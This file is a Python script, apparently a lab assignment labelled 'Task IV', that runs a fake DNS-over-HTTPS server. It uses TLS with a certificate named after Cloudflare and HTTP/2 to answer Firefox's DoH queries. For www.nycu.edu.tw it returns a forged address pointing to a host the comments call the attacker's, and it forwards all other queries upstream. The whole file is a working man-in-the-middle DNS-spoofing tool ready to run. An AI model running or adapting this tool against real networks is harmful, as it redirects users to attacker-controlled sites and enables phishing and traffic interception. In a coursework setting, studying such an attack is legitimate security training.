#!/usr/bin/env python3
"""
Task IV: Fake DoH Server
Uses raw asyncio + h2 (no hypercorn) to avoid SSL close crash
"""

import ssl
import asyncio
import socket
import base64
import urllib.parse

from h2.config import H2Configuration
from h2.connection import H2Connection
from h2.events import (
    RequestReceived,
    DataReceived,
    StreamEnded,
    StreamReset,
    ConnectionTerminated,
)
from dnslib import DNSRecord, RR, QTYPE, A

# --- 設定區 ---
LISTEN_IP = "0.0.0.0"
LISTEN_PORT = 4443  # 配合 firewall 轉發的 DoH Port

CERT_FILE = "certificates/cloudflare.crt"
KEY_FILE = "certificates/cloudflare.key"

TARGET_DOMAIN = "www.nycu.edu.tw"
FAKE_WEB_IP = "10.0.2.7"  # 防火牆設定的 ATTACKER_IP_B


def process_dns(query_data):
    """用 dnslib 解析 DNS query，spoof 目標，其餘轉發。"""
    req = DNSRecord.parse(query_data)
    qname = str(req.q.qname).rstrip('.')

    if qname == TARGET_DOMAIN:
        print(f"[Spoof] {qname} -> {FAKE_WEB_IP}")
        reply = req.reply()
        reply.add_answer(RR(req.q.qname, QTYPE.A, rdata=A(FAKE_WEB_IP), ttl=60))
        return reply.pack()
    else:
        print(f"[Pass ] {qname}")
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(3.0)
        try:
            sock.sendto(query_data, ("8.8.8.8", 53))
            resp, _ = sock.recvfrom(4096)
            return resp
        except Exception:
            reply = req.reply()
            reply.header.rcode = 2  # SERVFAIL
            return reply.pack()
        finally:
            sock.close()


class H2DoHHandler:
    """Handle one HTTP/2 + TLS connection from Firefox."""

    def __init__(self, reader, writer):
        self.reader = reader
        self.writer = writer
        cfg = H2Configuration(client_side=False)
        self.h2 = H2Connection(config=cfg)
        self.streams = {}

    async def run(self):
        self.h2.initiate_connection()
        await self._flush()

        try:
            while True:
                raw = await self.reader.read(65536)
                if not raw:
                    break

                events = self.h2.receive_data(raw)
                for ev in events:
                    if isinstance(ev, RequestReceived):
                        self.streams[ev.stream_id] = {
                            'headers': dict(ev.headers),
                            'data': b'',
                        }
                    elif isinstance(ev, DataReceived):
                        if ev.stream_id in self.streams:
                            self.streams[ev.stream_id]['data'] += ev.data
                        self.h2.acknowledge_received_data(
                            ev.flow_controlled_length, ev.stream_id
                        )
                    elif isinstance(ev, StreamEnded):
                        self._respond(ev.stream_id)
                    elif isinstance(ev, ConnectionTerminated):
                        return
                    elif isinstance(ev, StreamReset):
                        self.streams.pop(ev.stream_id, None)

                await self._flush()

        except (ssl.SSLError, ConnectionError, OSError, BrokenPipeError):
            pass  # graceful close
        except Exception as e:
            print(f"[-] Unexpected: {e}")
        finally:
            await self._safe_close()

    def _respond(self, sid):
        info = self.streams.pop(sid, None)
        if info is None:
            return

        hdrs = info['headers']
        method = hdrs.get(b':method', b'GET').decode()
        path = hdrs.get(b':path', b'/').decode()

        if '/dns-query' not in path:
            self._send(sid, 404, b'Not Found')
            return

        query = b''
        if method == 'GET' and '?' in path:
            qs = urllib.parse.parse_qs(path.split('?', 1)[1])
            if 'dns' in qs:
                b64 = qs['dns'][0]
                b64 += '=' * ((4 - len(b64) % 4) % 4)
                query = base64.urlsafe_b64decode(b64)
        elif method == 'POST':
            query = info['data']

        if not query:
            self._send(sid, 400, b'Bad Request')
            return

        try:
            dns_resp = process_dns(query)
        except Exception as e:
            print(f"[-] DNS Error: {e}")
            self._send(sid, 400, b'Bad Format')
            return

        self._send(sid, 200, dns_resp, ctype='application/dns-message')

    def _send(self, sid, status, body, ctype='text/plain'):
        try:
            self.h2.send_headers(sid, [
                (':status', str(status)),
                ('content-type', ctype),
                ('content-length', str(len(body))),
            ])
            self.h2.send_data(sid, body, end_stream=True)
        except Exception:
            pass

    async def _flush(self):
        out = self.h2.data_to_send()
        if out:
            try:
                self.writer.write(out)
                await self.writer.drain()
            except (ssl.SSLError, ConnectionError, OSError):
                pass

    async def _safe_close(self):
        try:
            self.writer.close()
            await self.writer.wait_closed()
        except Exception:
            pass


async def on_connect(reader, writer):
    handler = H2DoHHandler(reader, writer)
    await handler.run()


async def main():
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(CERT_FILE, KEY_FILE)
    ctx.set_alpn_protocols(["h2"])

    srv = await asyncio.start_server(on_connect, LISTEN_IP, LISTEN_PORT, ssl=ctx)
    print(f"Fake DoH (HTTP/2) | {LISTEN_IP}:{LISTEN_PORT}")
    print(f"Cert : {CERT_FILE}")
    print(f"Spoof: {TARGET_DOMAIN} -> {FAKE_WEB_IP}\n")

    async with srv:
        await srv.serve_forever()


if __name__ == '__main__':
    asyncio.run(main())
